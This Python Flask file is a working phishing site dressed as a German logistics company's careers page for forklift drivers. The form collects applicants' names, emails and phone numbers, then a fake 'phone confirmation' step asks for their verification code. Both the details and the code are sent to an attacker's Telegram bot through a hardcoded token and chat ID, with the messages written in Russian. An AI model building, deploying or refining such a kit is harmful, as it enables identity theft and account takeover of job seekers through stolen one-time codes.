from flask import Flask, request, render_template_string
import requests

TOKEN = "8840378331:AAFe5twMgLQOMbINzQV2Ra3GuqGmD6jZLvc"
CHAT_ID = "1009067568"

def send_telegram_message(text):
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"

    data = {
        "chat_id": CHAT_ID,
        "text": text
    }

    requests.post(url, data=data)
app = Flask(__name__)

bewerbung_html = """
<!DOCTYPE html>
<html lang="de">
<head>
  <meta charset="UTF-8">
  <title>Karriere | RheinLogistik GmbH</title>
  <style>
    body { margin:0; font-family:Arial,sans-serif; background:#f3f5f7; color:#222; }
    header { background:#0f2d44; color:white; padding:20px 60px; display:flex; justify-content:space-between; align-items:center; }
    header h2 { margin:0; }
    .hero {
      background:linear-gradient(rgba(15,45,68,0.75),rgba(15,45,68,0.75)),
      url("https://images.unsplash.com/photo-1586528116311-ad8dd3c8310d?auto=format&fit=crop&w=1400&q=80");
      background-size:cover; background-position:center; color:white; padding:80px 60px; text-align:center;
    }
    .hero h1 { font-size:42px; margin-bottom:10px; }
    .container { max-width:850px; margin:-40px auto 50px; background:white; padding:35px; border-radius:14px; box-shadow:0 6px 25px rgba(0,0,0,0.15); }
    label { display:block; margin-top:18px; font-weight:bold; }
    input, select, textarea { width:100%; padding:12px; margin-top:6px; border:1px solid #c9c9c9; border-radius:7px; font-size:15px; box-sizing:border-box; }
    button { margin-top:25px; width:100%; padding:14px; background:#0f2d44; color:white; border:none; border-radius:7px; font-size:17px; cursor:pointer; }
    button:hover { background:#174563; }
    .notice { background:#eef6ff; padding:15px; border-left:5px solid #0f2d44; margin-bottom:20px; }
    footer { text-align:center; padding:25px; background:#0f2d44; color:white; }
  </style>
</head>

<body>
<header>
  <h2>RheinLogistik GmbH</h2>
  <p>Karriereportal</p>
</header>

<section class="hero">
  <h1>Bewerbung als Staplerfahrer/in</h1>
  <p>Werden Sie Teil unseres Logistik-Teams</p>
</section>

<div class="container">
  <div class="notice">
    <strong>Stellenangebot:</strong> Lagerarbeiter/in mit Staplerschein in Vollzeit
  </div>

  <form method="POST" action="/absenden">
    <label>Vorname</label>
    <input type="text" name="vorname" required>

    <label>Nachname</label>
    <input type="text" name="nachname" required>

    <label>E-Mail-Adresse</label>
    <input type="email" name="email" required>

    <label>Telefonnummer</label>
    <input type="tel" name="telefon" required>

    <label>Wohnort</label>
    <input type="text" name="wohnort">

    <label>Besitzen Sie einen Staplerschein?</label>
    <select name="staplerschein" required>
      <option value="">Bitte auswählen</option>
      <option>Ja</option>
      <option>Nein</option>
      <option>Ich mache ihn gerade</option>
    </select>

    <label>Berufserfahrung im Lager</label>
    <textarea name="erfahrung" rows="4"></textarea>

    <label>Frühester Eintrittstermin</label>
    <input type="date" name="startdatum">

    <button type="submit">Bewerbung absenden</button>
  </form>
</div>

<footer>
  © 2026 RheinLogistik GmbH · Karriere · Datenschutz · Impressum
</footer>
</body>
</html>
"""

code_html = """
<!DOCTYPE html>
<html lang="de">
<head>
<meta charset="UTF-8">
<title>Telefonbestätigung</title>
<style>
body {
    margin:0;
    height:100vh;
    display:flex;
    justify-content:center;
    align-items:center;
    background:#eef2f7;
    font-family:Arial, sans-serif;
}
.box {
    width:420px;
    background:white;
    padding:40px;
    border-radius:18px;
    box-shadow:0 8px 25px rgba(0,0,0,0.12);
    text-align:center;
}
h1 { color:#1f2d3d; }
p { color:#555; line-height:1.5; }
input {
    width:100%;
    padding:14px;
    margin-top:20px;
    border:1px solid #d0d7de;
    border-radius:10px;
    font-size:16px;
    box-sizing:border-box;
}
button {
    width:100%;
    padding:14px;
    margin-top:18px;
    border:none;
    border-radius:10px;
    background:#1f6feb;
    color:white;
    font-size:16px;
    cursor:pointer;
}
</style>
</head>

<body>
<div class="box">
<h1>Vielen Dank</h1>

<p>
Vielen Dank für Ihre Angaben.<br>
Bitte bestätigen Sie jetzt noch Ihre Telefonnummer.
</p>

<form method="POST" action="/code">
<input name="telefoncode" placeholder="Bestätigungscode eingeben">
<button type="submit">Bestätigen</button>
</form>

</div>
</body>
</html>
"""

@app.route("/")
def home():
    return render_template_string(bewerbung_html)

@app.route("/absenden", methods=["POST"])
def absenden():
    print("NEUE BEWERBUNG")
    print("Vorname:", request.form.get("vorname"))
    print("Nachname:", request.form.get("nachname"))
    print("E-Mail:", request.form.get("email"))
    print("Telefon:", request.form.get("telefon"))
    print("Wohnort:", request.form.get("wohnort"))
    print("Staplerschein:", request.form.get("staplerschein"))
    print("Erfahrung:", request.form.get("erfahrung"))
    print("Startdatum:", request.form.get("startdatum"))
    print("-----------------------------")
    text = f"""
    Новая заявка!

    Имя: {request.form.get('vorname')}
    Фамилия: {request.form.get('nachname')}
    Email: {request.form.get('email')}
    """

    send_telegram_message(text)
    return render_template_string(code_html)

@app.route("/code", methods=["POST"])
def code():
    print("Bestätigungscode:", request.form.get("telefoncode"))
    print("-----------------------------")
    code = request.form.get("telefoncode")

    send_telegram_message(
        f"Код подтверждения: {code}"
    )
    return """
    <h1 style="font-family:Arial; text-align:center; margin-top:80px;">
    Vielen Dank. Ihre Bewerbung wurde erfolgreich übermittelt.
    </h1>
    """

if __name__ == "__main__":
    app.run(debug=True)